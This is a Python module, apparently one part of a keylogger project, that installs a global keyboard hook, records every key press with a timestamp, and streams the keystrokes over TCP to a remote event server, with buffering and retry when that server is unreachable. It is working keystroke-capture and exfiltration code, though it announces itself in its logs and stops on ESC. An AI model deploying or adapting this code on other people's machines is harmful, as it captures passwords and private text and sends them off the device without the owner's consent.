"""Keyboard capture side.

A low-level keyboard hook calls back on every key press. The callback only
pushes events into a thread-safe queue, because hook handlers must return
quickly on Windows to avoid dropping keys. A separate sender thread drains
the queue and forwards the events to the event server over TCP, retrying
with a bounded buffer while the server is temporarily unavailable.

Capture stops on the ESC key or on Ctrl+C.
"""

import logging
import socket
import threading
from datetime import datetime
from queue import Queue

import config
from protocol import event_to_bytes

log = logging.getLogger(__name__)

_STOP = threading.Event()
_EVENTS: Queue[tuple[str, str] | None] = Queue()

# Loaded lazily so that tests and linting can run without the library.
_keyboard = None  # type: ignore[assignment]

# Sender loop tuning.
_MAX_PENDING = 500
_RETRY_DELAY = 1.0


def _now() -> str:
    """Timestamp string with the local timezone offset."""
    return datetime.now().astimezone().isoformat(timespec="seconds")


def _on_press(event) -> None:
    """Keyboard hook callback: never blocks, just enqueues."""
    if event.name in config.STOP_KEYS:
        _STOP.set()
    _EVENTS.put((event.name, _now()))


def _install_hook() -> None:
    global _keyboard
    if _keyboard is None:
        import keyboard  # type: ignore[import-not-found]

        _keyboard = keyboard
    _keyboard.on_press(_on_press, suppress=False)
    log.info("Keyboard hook installed.")


def _flush(host: str, port: int, pending: list[tuple[str, str]]) -> bool:
    """Send every pending event to the server in a single connection."""
    payload = b"".join(
        event_to_bytes(key, timestamp) for key, timestamp in pending
    )
    try:
        with socket.create_connection((host, port), timeout=3.0) as sock:
            sock.sendall(payload)
        return True
    except OSError as err:
        log.debug("Could not deliver events to %s:%s: %s", host, port, err)
        return False


def _sender_loop(host: str, port: int) -> None:
    pending: list[tuple[str, str]] = []
    server_was_down = False

    while not _STOP.is_set():
        if not pending:
            item = _EVENTS.get()
            if item is None:  # stop sentinel
                break
            pending.append(item)

        if _flush(host, port, pending):
            if server_was_down:
                log.info(
                    "Event server is back; flushed %d buffered event(s).",
                    len(pending),
                )
            server_was_down = False
            pending.clear()
        else:
            server_was_down = True
            if len(pending) > _MAX_PENDING:
                dropped = pending.pop(0)
                log.warning(
                    "Dropping oldest buffered event to bound memory: %r", dropped
                )
            log.warning(
                "Event server unavailable; %d event(s) buffered.", len(pending)
            )
            _STOP.wait(_RETRY_DELAY)


def run(host: str, port: int) -> None:
    """Install the hook and block until stopped (ESC key or Ctrl+C)."""
    _STOP.clear()
    try:
        _install_hook()
    except (ImportError, OSError) as err:
        log.error("Could not install the keyboard hook: %s", err)
        log.error(
            "On Linux this usually requires root: run 'sudo python main.py'. "
            "On headless systems (no display server) the hook is unavailable."
        )
        return
    log.info("Capture started. Press ESC or Ctrl+C to stop.")
    sender = threading.Thread(
        target=_sender_loop,
        args=(host, port),
        name="keylogger-sender",
        daemon=True,
    )
    sender.start()
    try:
        _STOP.wait()
    finally:
        stop()


def stop() -> None:
    """Unhook the keyboard and wake the sender thread for a clean exit."""
    _STOP.set()
    _EVENTS.put(None)
    if _keyboard is not None:
        _keyboard.unhook_all()  # type: ignore[union-attr]
